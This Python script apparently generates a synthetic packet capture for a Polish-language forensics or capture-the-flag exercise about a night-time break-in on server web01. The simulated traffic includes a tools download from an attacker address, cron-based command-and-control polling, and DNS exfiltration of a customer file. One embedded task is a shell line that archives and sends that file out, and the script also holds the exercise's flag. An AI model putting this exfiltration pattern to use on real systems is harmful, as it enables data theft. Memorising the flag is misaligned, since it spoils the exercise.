#!/usr/bin/env python3
# Nagranie ruchu serwera web01 z nocy włamania (ta sama historia co sprawy/auth.log i dowody/kopia-web01).
# Pakiety budowane ręcznie, ziarno stałe: liczby w zadaniach zawsze się zgadzają.
import random
import struct
import sys
from datetime import datetime, timedelta, timezone

out = sys.argv[1]
rnd = random.Random(11)
TZ = timezone(timedelta(hours=1))
WEB, DNS, ATK = '10.0.0.5', '10.0.0.2', '203.0.113.45'
MAC = {WEB: b'\x52\x54\x00\x00\x00\x05'}
GW = b'\x52\x54\x00\x00\x00\x01'
packets = []


def ip2b(ip):
    return bytes(int(x) for x in ip.split('.'))


def csum(data):
    if len(data) % 2:
        data += b'\0'
    s = sum(struct.unpack(f'!{len(data) // 2}H', data))
    while s >> 16:
        s = (s & 0xffff) + (s >> 16)
    return ~s & 0xffff


def emit(t, src, dst, proto, l4):
    ip = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(l4), rnd.randint(0, 65535), 0x4000, 64, proto, 0, ip2b(src), ip2b(dst))
    ip = ip[:10] + struct.pack('!H', csum(ip)) + ip[12:]
    eth = (MAC.get(dst, GW) + MAC.get(src, GW) + b'\x08\x00')
    packets.append((t, eth + ip + l4))


def l4sum(src, dst, proto, seg):
    return csum(ip2b(src) + ip2b(dst) + struct.pack('!BBH', 0, proto, len(seg)) + seg)


def tcp(t, src, sp, dst, dp, seq, ack, flags, data=b''):
    hdr = struct.pack('!HHIIBBHHH', sp, dp, seq & 0xffffffff, ack & 0xffffffff, 0x50, flags, 64240, 0, 0)
    seg = hdr + data
    seg = seg[:16] + struct.pack('!H', l4sum(src, dst, 6, seg)) + seg[18:]
    emit(t, src, dst, 6, seg)


def udp(t, src, sp, dst, dp, data):
    seg = struct.pack('!HHHH', sp, dp, 8 + len(data), 0) + data
    seg = seg[:6] + struct.pack('!H', l4sum(src, dst, 17, seg) or 0xffff) + seg[8:]
    emit(t, src, dst, 17, seg)


def session(t, cli, srv, dport, request, response, chunk=1400):
    """Pełne połączenie TCP: uzgodnienie, żądanie, odpowiedź w kawałkach, zamknięcie."""
    sp = rnd.randint(40000, 60000)
    a, b = rnd.randint(1, 2**31), rnd.randint(1, 2**31)
    S, A, PA, FA = 0x02, 0x10, 0x18, 0x11
    step = timedelta(milliseconds=rnd.randint(20, 60))
    tcp(t, cli, sp, srv, dport, a, 0, S); t += step
    tcp(t, srv, dport, cli, sp, b, a + 1, S | A); t += step
    tcp(t, cli, sp, srv, dport, a + 1, b + 1, A)
    a += 1; b += 1
    t += step; tcp(t, cli, sp, srv, dport, a, b, PA, request); a += len(request)
    for i in range(0, len(response), chunk):
        part = response[i:i + chunk]
        t += timedelta(milliseconds=rnd.randint(2, 9)); tcp(t, srv, dport, cli, sp, b, a, PA if i + chunk >= len(response) else A, part); b += len(part)
        tcp(t + timedelta(milliseconds=1), cli, sp, srv, dport, a, b, A)
    t += step; tcp(t, srv, dport, cli, sp, b, a, FA)
    tcp(t + timedelta(milliseconds=1), cli, sp, srv, dport, a, b + 1, FA)
    tcp(t + timedelta(milliseconds=2), srv, dport, cli, sp, b + 1, a + 1, A)


def dns_name(name):
    return b''.join(bytes([len(p)]) + p.encode() for p in name.split('.')) + b'\0'


def dns(t, name, answer):
    qid, sp = rnd.randint(0, 65535), rnd.randint(30000, 60000)
    q = struct.pack('!HHHHHH', qid, 0x0100, 1, 0, 0, 0) + dns_name(name) + struct.pack('!HH', 1, 1)
    udp(t, WEB, sp, DNS, 53, q)
    if answer:
        r = struct.pack('!HHHHHH', qid, 0x8180, 1, 1, 0, 0) + dns_name(name) + struct.pack('!HH', 1, 1) \
            + b'\xc0\x0c' + struct.pack('!HHIH', 1, 1, 300, 4) + ip2b(answer)
    else:  # NXDOMAIN
        r = struct.pack('!HHHHHH', qid, 0x8183, 1, 0, 0, 0) + dns_name(name) + struct.pack('!HH', 1, 1)
    udp(t + timedelta(milliseconds=rnd.randint(3, 15)), DNS, 53, WEB, sp, r)


def http_get(t, host, port, path, ua, body, ctype):
    req = f'GET {path} HTTP/1.1\r\nHost: {host}{":" + str(port) if port != 80 else ""}\r\nUser-Agent: {ua}\r\nAccept: */*\r\nConnection: close\r\n\r\n'.encode()
    resp = (f'HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: {ctype}\r\nContent-Length: {len(body)}\r\nConnection: close\r\n\r\n').encode() + body
    session(t, WEB, host, port, req, resp)


start = datetime(2026, 12, 3, 2, 20, 0, tzinfo=TZ)

# Zwykły ruch: zapytania DNS i aktualizacje systemu
for i in range(12):
    t = start + timedelta(minutes=rnd.randint(0, 39), seconds=rnd.randint(0, 59))
    dns(t, rnd.choice(['archive.ubuntu.com', 'ntp.ubuntu.com', 'api.firma.lab', 'poczta.firma.lab']), f'10.0.0.{rnd.randint(20, 60)}')

# 02:23:55: pobranie narzędzi (wget z historii poleceń)
tools = bytes(rnd.getrandbits(8) for _ in range(28000))
http_get(start + timedelta(minutes=3, seconds=55), ATK, 80, '/narzedzia.tar.gz', 'Wget/1.21.4', b'\x1f\x8b' + tools[2:], 'application/gzip')

# Od 02:25: skrypt z crona co 5 minut pyta o polecenia
for i in range(6):
    t = start + timedelta(minutes=5 + 5 * i, seconds=rnd.randint(0, 2))
    task = b'#!/bin/sh\nsleep 1\n' if i != 3 else b'#!/bin/sh\ntar czf - /srv/kopie/klienci.csv | xxd -p | wyslij-przez-dns\n'
    http_get(t, ATK, 8080, '/zadanie', 'curl/8.5.0', task, 'text/plain')

# 02:40: wynoszenie danych w nazwach DNS (szesnastkowo, po 30 znaków)
secret = 'klienci.csv: 1842 rekordy, pierwszy: Jan Nowak, jan@firma.lab. PA{dns_wynosi_dane}\n'.encode().hex()
t = start + timedelta(minutes=20, seconds=4)
for i in range(0, len(secret), 30):
    t += timedelta(milliseconds=rnd.randint(300, 900))
    dns(t, f'{secret[i:i + 30]}.kowalski-wsparcie.example', None)

packets.sort(key=lambda p: p[0])
with open(f'{out}/ruch-web01.pcap', 'wb') as f:
    f.write(struct.pack('<IHHiIII', 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1))
    for t, data in packets:
        us = int(t.timestamp() * 1_000_000)
        f.write(struct.pack('<IIII', us // 1_000_000, us % 1_000_000, len(data), len(data)) + data)
